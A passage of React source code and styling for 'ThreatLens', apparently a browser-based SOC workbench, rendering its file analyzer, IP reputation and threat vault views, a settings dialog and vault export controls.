  const vaultShown = useMemo(() => vault.filter((x) => (vkind === 'all' || x.kind === vkind) && (!vq || `${x.title} ${x.sub} ${x.verdict}`.toLowerCase().includes(vq.toLowerCase()))), [vault, vq, vkind]);
  const openVault = (it) => {
    if (it.kind === 'file') { setCurrent({ report: it.data, bytes: null }); setTab('file'); }
    else { setIpItems((items) => [it.data, ...items.filter((x) => x.ipAddress !== it.data.ipAddress)]); setIpSel(it.data.ipAddress); setTab('ip'); }
  };
  const selIp = ipItems.find((x) => x.ipAddress === ipSel);
  const titles = { file: 'Static file analyzer', ip: 'IP reputation', vault: 'Threat vault' };

  const settingsModal = showSettings && (
        <div className="modal" onClick={() => setShowSettings(false)}>
          <div className="panel dlg" role="dialog" aria-label="Settings" onClick={(e) => e.stopPropagation()}>
            <h2>Settings</h2>
            <fieldset className="fs">
              <legend>Data source</legend>
              <label className="radio"><input type="radio" checked={settings.mode === 'offline'} onChange={() => changeMode('offline')} /><span><b>Offline test mode</b><br /><span className="mu small">File analysis is real. IP reputation is simulated.</span></span></label>
              <label className="radio"><input type="radio" checked={settings.mode === 'live'} onChange={() => changeMode('live')} /><span><b>Live server</b><br /><span className="mu small">IP lookups and server scans use your backend.</span></span></label>
            </fieldset>
            <label className="small">Backend URL</label>
            <input className="inp mono" value={settings.apiUrl} onChange={(e) => setSettings({ ...settings, apiUrl: e.target.value.replace(/\/$/, '') })} />
            <p className="small mu" style={{ marginBottom: 0 }}>Live mode expects POST /api/auth/register and /api/auth/login to return {'{ token, user: { id, name, email } }'}.</p>
            <div className="row gap" style={{ marginTop: 10 }}>
              <button className="btn" onClick={testConn}>Test connection</button><span className="small mu">{conn}</span>
            </div>
            <div className="row between" style={{ marginTop: 20 }}>
              <button className="btn danger" onClick={() => { if (window.confirm('Delete all accounts, settings and saved reports in this browser?')) { try { Object.keys(localStorage).filter((k) => k.startsWith('tl.')).forEach((k) => localStorage.removeItem(k)); sessionStorage.removeItem(LS.session); } catch { /* ignore */ } window.location.reload(); } }}>Reset all local data</button>
              <button className="btn pri" onClick={() => setShowSettings(false)}>Done</button>
            </div>
          </div>
        </div>
      );

  if (!session) {
    return (
      <div className="authwrap">
        <style>{CSS}</style>
        <AuthScreen settings={settings} notice={authNotice} onAuth={handleAuth} onSettings={() => setShowSettings(true)} />
        {settingsModal}
      </div>
    );
  }

  return (
    <div className="tl">
      <style>{CSS}</style>

      <aside className="side">
        <div className="brand">ThreatLens<small>SOC workbench</small></div>
        {[['file', 'File analyzer', current ? 1 : 0], ['ip', 'IP reputation', ipItems.length], ['vault', 'Threat vault', vault.length]].map(([id, label, n]) => (
          <button key={id} className={'nav' + (tab === id ? ' on' : '')} onClick={() => { setTab(id); setErr(''); }}>{label}<span className="cnt">{n}</span></button>
        ))}
        <div className="grow" />
        <div className="userbox">
          <div className="trunc"><b>{session.user.name}</b></div>
          <div className="trunc small mu" title={session.user.email}>{session.user.email}</div>
          <button className="btn sm" style={{ marginTop: 8, width: '100%' }} onClick={() => logout()}>Sign out</button>
        </div>
        <div className="foot small mu">Files are analyzed in your browser. Nothing is uploaded unless you choose Send to server.</div>
      </aside>

      <main className="main">
        <div className="top">
          <h1>{titles[tab]}</h1>
          <div className="row gap wrap">
            <span className="pill" style={{ borderColor: settings.mode === 'live' ? 'var(--grn)' : 'var(--amb)' }}>{settings.mode === 'live' ? 'Live server' : 'Offline test mode'}</span>
            <label className="row gap small" style={{ cursor: 'pointer' }}><input type="checkbox" checked={settings.defang} onChange={(e) => setSettings({ ...settings, defang: e.target.checked })} /> Defang indicators</label>
            <button className="btn sm" onClick={() => setShowSettings(true)}>Settings</button>
          </div>
        </div>

        {err && <div className="alert" role="alert">{err}</div>}
        {busy && <div className="busy" role="status">{busy}</div>}

        {tab === 'file' && (
          <div className="stack">
            <div className={'drop' + (drag ? ' over' : '')}
              onDragOver={(e) => { e.preventDefault(); setDrag(true); }} onDragLeave={() => setDrag(false)}
              onDrop={(e) => { e.preventDefault(); setDrag(false); onFile(e.dataTransfer.files[0]); }}>
              <input ref={inp} type="file" hidden onChange={(e) => { onFile(e.target.files[0]); e.target.value = ''; }} />
              <div><strong>Drop a file to analyze</strong><div className="mu small">Hashes, entropy, headers, strings and indicators are computed locally. Limit {fmtSize(MAX_BYTES)}.</div></div>
              <div className="row gap wrap">
                <button className="btn pri" onClick={() => inp.current.click()}>Choose file</button>
                <button className="btn" onClick={() => loadDemo('pe')}>Demo: packed executable</button>
                <button className="btn" onClick={() => loadDemo('script')}>Demo: dropper script</button>
              </div>
            </div>
            {current && <FileReport key={current.report.id} rep={current.report} bytes={current.bytes} d={d} notify={notify} onPivot={pivot} onNote={setNote} settings={settings} onServerScan={serverScan} scanning={scanning} />}
          </div>
        )}

        {tab === 'ip' && (
          <div className="stack">
            <div className="panel">
              <textarea className="inp mono" rows={3} placeholder={'One or more IP addresses, separated by spaces, commas or new lines\n203.0.113.45  198.51.100.23'} value={ipText} onChange={(e) => setIpText(e.target.value)} aria-label="IP addresses" />
              <input className="inp" style={{ marginTop: 8 }} placeholder="Analyst note, for example: seen in failed SSH logins" value={ipNote} onChange={(e) => setIpNote(e.target.value)} aria-label="Analyst note" />
              <div className="row gap wrap" style={{ marginTop: 10 }}>
                <button className="btn pri" disabled={!!busy} onClick={() => runIps(ipText.split(/[\s,;]+/))}>Check reputation</button>
                <button className="btn" onClick={() => setIpText('203.0.113.45\n198.51.100.23\n8.8.8.8\n10.0.0.5')}>Fill sample addresses</button>
                {ipItems.length > 0 && <button className="btn" onClick={() => { setIpItems([]); setIpSel(null); }}>Clear results</button>}
              </div>
            </div>
            {ipItems.length > 0 && (
              <div className="panel">
                <h3>Results <span className="cnt">{ipItems.length}</span></h3>
                <div className="scroll">
                  <table className="tbl hover">
                    <thead><tr><th>Address</th><th>Verdict</th><th style={{ width: 160 }}>Abuse confidence</th><th>Country</th><th>Provider</th></tr></thead>
                    <tbody>
                      {ipItems.map((r) => (
                        <tr key={r.ipAddress} className={r.ipAddress === ipSel ? 'sel' : ''} onClick={() => setIpSel(r.ipAddress)} tabIndex={0} onKeyDown={(e) => e.key === 'Enter' && setIpSel(r.ipAddress)}>
                          <td className="mono">{d(r.ipAddress)}</td>
                          <td><Badge verdict={r.verdict} /></td>
                          <td><div className="row gap"><Meter value={r.abuseConfidenceScore} color={verdictColor(r.verdict)} /><span className="mono small">{r.abuseConfidenceScore}%</span></div></td>
                          <td>{r.countryCode}</td><td>{r.isp}</td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                </div>
              </div>
            )}
            {selIp && <IpReport r={selIp} d={d} notify={notify} />}
          </div>
        )}

        {tab === 'vault' && (
          <div className="stack">
            <div className="panel">
              <div className="row between wrap gap">
                <div className="row gap wrap">
                  <input className="inp sm" placeholder="Search the vault" value={vq} onChange={(e) => setVq(e.target.value)} aria-label="Search vault" />
                  {['all', 'file', 'ip'].map((k) => <button key={k} className={'btn sm' + (vkind === k ? ' pri' : '')} onClick={() => setVkind(k)}>{k === 'all' ? 'All' : k === 'file' ? 'Files' : 'IPs'}</button>)}
                </div>
                <div className="row gap wrap">
                  <button className="btn sm" disabled={!vault.length} onClick={() => download('threatlens-iocs.csv', iocCsv(vault), 'text/csv')}>Export indicators .csv</button>
                  <button className="btn sm" disabled={!vault.length} onClick={() => download('threatlens-vault.json', JSON.stringify(vault, null, 2), 'application/json')}>Export vault .json</button>
                  <button className="btn sm danger" disabled={!vault.length} onClick={() => { if (window.confirm('Delete everything in the vault?')) setVault([]); }}>Clear vault</button>
                </div>
              </div>
              <div className="row gap wrap small mu" style={{ marginTop: 10 }}>
                <span>{vault.filter((x) => x.verdict === 'Malicious').length} malicious</span>
                <span>{vault.filter((x) => x.verdict === 'Suspicious').length} suspicious</span>
                <span>{vault.filter((x) => x.verdict === 'Low Risk' || x.verdict === 'Internal').length} low risk or internal</span>
              </div>
            </div>
            <div className="panel">
              {vaultShown.length === 0 && <p className="mu">{vault.length ? 'Nothing matches your search.' : 'The vault is empty. Analyze a file or check an IP address and it will be saved here automatically.'}</p>}
              <ul className="vault">
                {vaultShown.map((it) => (
                  <li key={it.id}>
                    <button className="vmain" onClick={() => openVault(it)}>
                      <span className="tag">{it.kind === 'file' ? 'file' : 'ip'}</span>
                      <span className="grow trunc"><b>{it.kind === 'ip' ? d(it.title) : it.title}</b><span className="mu small"> {it.sub}</span></span>
                      <span className="mono small mu">{it.score}</span>
                      <Badge verdict={it.verdict} />
                      <span className="small mu">{fmtTime(it.ts)}</span>
                    </button>
                    <button className="btn sm" aria-label={`Delete ${it.title}`} onClick={() => setVault((v) => v.filter((x) => x.id !== it.id))}>Delete</button>
                  </li>
                ))}
              </ul>
            </div>
          </div>
        )}
      </main>

      {settingsModal}
      {toast && <div className="toast" role="status">{toast}</div>}
    </div>
  );
}

/* ═════════════════════ styles ═════════════════════ */
const CSS = `
@import url('https://fonts.googleapis.com/css2?family=IBM+Plex+Mono:wght@400;500&family=IBM+Plex+Sans:wght@400;500;600&display=swap');
:root{--bg:#0c1116;--s1:#121a22;--s2:#1a2530;--line:#26343f;--tx:#dce6ee;--mu:#8397a7;--ac:#7cc4ff;--red:#ff6b6b;--amb:#f2b84b;--grn:#58d68d;
--mono:'IBM Plex Mono',ui-monospace,Menlo,Consolas,monospace;--sans:'IBM Plex Sans',system-ui,-apple-system,'Segoe UI',sans-serif}
*{box-sizing:border-box}
body{margin:0!important;display:block!important;background:var(--bg);color:var(--tx);font:14px/1.5 var(--sans)}
#root{max-width:none!important;margin:0!important;padding:0!important;text-align:left!important;width:100%!important}
h1{font-size:22px;font-weight:600;margin:0}h2{font-size:18px;font-weight:600;margin:0 0 4px}h3{font-size:15px;font-weight:600;margin:0 0 10px}h4{font-size:13px;font-weight:600;margin:0 0 8px}
code,.mono,pre{font-family:var(--mono)}code{font-size:12.5px;word-break:break-all}
a{color:var(--ac)}
.tl{display:grid;grid-template-columns:224px minmax(0,1fr);min-height:100vh}
.side{background:var(--s1);border-right:1px solid var(--line);padding:20px 12px;display:flex;flex-direction:column;gap:4px;position:sticky;top:0;height:100vh}
.brand{font-weight:600;font-size:19px;padding:0 10px 16px}.brand small{display:block;color:var(--mu);font-weight:400;font-size:12px}
.nav{display:flex;justify-content:space-between;align-items:center;width:100%;padding:9px 10px;border:0;border-radius:6px;background:none;color:var(--mu);cursor:pointer;font:inherit;text-align:left}
.nav:hover{background:var(--s2);color:var(--tx)}.nav.on{background:var(--s2);color:var(--tx);box-shadow:inset 3px 0 0 var(--ac)}
.cnt{font-family:var(--mono);font-size:12px;color:var(--mu);margin-left:6px}
.foot{padding:10px}
.main{padding:22px 28px 70px;min-width:0;max-width:1200px;width:100%}
.top{display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:12px;margin-bottom:18px}
.stack{display:flex;flex-direction:column;gap:16px}
.grid2{display:grid;grid-template-columns:repeat(auto-fit,minmax(340px,1fr));gap:16px;align-items:start}
.panel{background:var(--s1);border:1px solid var(--line);border-radius:10px;padding:18px}
.panel.inner{border-radius:6px;padding:12px 14px;background:var(--s1)}
.row{display:flex;align-items:center}.between{justify-content:space-between}.wrap{flex-wrap:wrap}.gap{gap:8px}.grow{flex:1;min-width:0}
.trunc{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.mu{color:var(--mu)}.small{font-size:12.5px}
.btn{font:inherit;font-size:13px;font-weight:500;padding:7px 13px;border-radius:6px;border:1px solid var(--line);background:var(--s2);color:var(--tx);cursor:pointer;text-decoration:none;display:inline-block}
.btn:hover:not(:disabled){border-color:var(--ac)}.btn:disabled{opacity:.45;cursor:not-allowed}
.btn.sm{padding:4px 9px;font-size:12px}.btn.pri{background:var(--ac);color:#08131c;border-color:var(--ac)}.btn.danger{color:var(--red)}
.lnk{background:none;border:0;color:var(--ac);cursor:pointer;font:inherit;font-size:12px;padding:0}.lnk:hover{text-decoration:underline}
:focus-visible{outline:2px solid var(--ac);outline-offset:2px}
.inp{width:100%;background:var(--bg);border:1px solid var(--line);border-radius:6px;color:var(--tx);padding:8px 10px;font:inherit;resize:vertical}
.inp.sm{width:auto;padding:4px 8px;font-size:12.5px}.inp.mono{font-family:var(--mono);font-size:13px}
.badge{color:#0b1218;font-weight:600;font-size:12px;padding:2px 11px;border-radius:999px;white-space:nowrap}
.pill{border:1px solid;border-radius:999px;padding:2px 11px;font-size:12px}
.tag{font-family:var(--mono);font-size:11px;border:1px solid var(--line);border-radius:4px;padding:0 6px;color:var(--mu);white-space:nowrap}.tag.big{font-family:var(--sans);font-size:12px;padding:2px 9px;color:var(--tx)}
.meter{flex:1;height:8px;background:var(--bg);border-radius:999px;overflow:hidden;border:1px solid var(--line);min-width:50px}.meter>div{height:100%}
.scorebox{margin-top:16px}
.drop{border:1.5px dashed var(--line);border-radius:10px;padding:20px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:14px;background:var(--s1)}
.drop.over{border-color:var(--ac);background:var(--s2)}
.alert{background:#3a1c22;border:1px solid var(--red);border-radius:6px;padding:10px 14px;margin-bottom:14px}
.note{background:#33290f;border:1px solid var(--amb);border-radius:6px;padding:8px 12px;margin-bottom:12px;font-size:12.5px}
.busy{background:var(--s2);border:1px solid var(--line);border-radius:6px;padding:10px 14px;margin-bottom:14px}
.strip{display:flex;gap:2px;height:38px}.cell{flex:1;border:0;border-radius:2px;cursor:pointer;padding:0;opacity:.92}.cell:disabled{cursor:default}.cell:hover:not(:disabled){opacity:1;outline:1px solid #fff}.cell.sel{outline:2px solid #fff;opacity:1}
.secbar{position:relative;height:20px;margin-top:4px}.secbar span{position:absolute;top:0;height:18px;background:var(--s2);border:1px solid var(--line);border-radius:3px;font:11px var(--mono);color:var(--mu);overflow:hidden;white-space:nowrap;padding:0 4px}
.legend{display:flex;gap:14px;flex-wrap:wrap;margin-top:8px}.legend i{display:inline-block;width:10px;height:10px;border-radius:2px;margin-right:5px;vertical-align:-1px}
.hex{background:var(--bg);border:1px solid var(--line);border-radius:6px;padding:10px 12px;margin-top:10px;overflow-x:auto;font:12.5px/1.6 var(--mono)}
.hrow{display:flex;gap:18px;white-space:nowrap}.hoff{color:var(--mu)}.hhex{display:grid;grid-template-columns:repeat(16,2.3ch);gap:0 .7ch;color:#a6dcff}.hasc{display:flex;color:var(--mu);letter-spacing:0}.hasc span{width:1ch}
.hit{background:var(--amb);color:#111;border-radius:2px}
.kv{display:grid;grid-template-columns:150px 1fr;gap:6px 14px;margin:0}.kv dt{color:var(--mu)}.kv dd{margin:0;min-width:0}
.kv.cols{grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:12px}.kv.cols dt{font-size:12px;margin-bottom:-8px}
.kv.wrapv{grid-template-columns:70px 1fr}
.scroll{overflow-x:auto}
.tbl{width:100%;border-collapse:collapse;font-size:13px}.tbl th{text-align:left;color:var(--mu);font-weight:500;padding:6px 10px;border-bottom:1px solid var(--line)}.tbl td{padding:8px 10px;border-bottom:1px solid var(--line)}
.tbl.hover tbody tr{cursor:pointer}.tbl.hover tbody tr:hover,.tbl tr.sel{background:var(--s2)}
.finds,.iocs,.vault{list-style:none;padding:0;margin:0}
.finds li{border-left:3px solid;background:var(--bg);border-radius:0 6px 6px 0;padding:10px 12px;margin-bottom:8px}
.evid{display:block;margin-top:6px;color:#ffb3b3;background:#1a1114;padding:6px 8px;border-radius:4px}
.iocs li{display:flex;align-items:center;gap:8px;padding:5px 0;border-bottom:1px solid var(--line)}.iocs li:last-child{border:0}
.strings{max-height:340px;overflow:auto;margin-top:10px;background:var(--bg);border:1px solid var(--line);border-radius:6px;padding:6px 10px}
.srow{display:flex;gap:10px;align-items:baseline;padding:2px 0}
.code{background:var(--bg);border:1px solid var(--line);border-radius:6px;padding:10px;overflow:auto;font-size:12px;max-height:280px}
.vault li{display:flex;gap:8px;align-items:center;margin-bottom:6px}
.vmain{flex:1;min-width:0;display:flex;gap:12px;align-items:center;text-align:left;background:var(--bg);border:1px solid var(--line);border-radius:6px;padding:9px 12px;color:var(--tx);font:inherit;cursor:pointer}.vmain:hover{border-color:var(--ac)}
.modal{position:fixed;inset:0;background:rgba(5,9,13,.7);display:grid;place-items:center;padding:16px;z-index:20}
.dlg{width:min(520px,100%)}.fs{border:1px solid var(--line);border-radius:8px;margin:0 0 14px;padding:8px 12px}.radio{display:flex;gap:10px;align-items:flex-start;padding:6px 0;cursor:pointer}
.toast{position:fixed;bottom:22px;left:50%;transform:translateX(-50%);background:var(--s2);border:1px solid var(--ac);border-radius:6px;padding:8px 16px;z-index:30}
.authwrap{min-height:100vh;display:grid;place-items:center;padding:20px}.auth{width:min(430px,100%);padding:24px}
.seg{display:grid;grid-template-columns:1fr 1fr;gap:4px;background:var(--bg);border:1px solid var(--line);border-radius:8px;padding:4px;margin:18px 0 14px}
.seg button{border:0;border-radius:5px;padding:7px;background:none;color:var(--mu);font:inherit;font-weight:500;cursor:pointer}.seg button.on{background:var(--s2);color:var(--tx)}
.field{margin-bottom:12px}.field label{display:block;font-size:12.5px;color:var(--mu);margin-bottom:4px}
.userbox{border-top:1px solid var(--line);padding:12px 10px 4px}
@media(max-width:860px){.userbox{display:none}.tl{grid-template-columns:1fr}.side{position:static;height:auto;flex-direction:row;flex-wrap:wrap;align-items:center;padding:10px}.brand{padding:0 10px 0 4px}.foot{display:none}.main{padding:16px 14px 60px}.kv{grid-template-columns:1fr}.kv dt{margin-bottom:-4px}}
@media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important;scroll-behavior:auto!important}}
`;
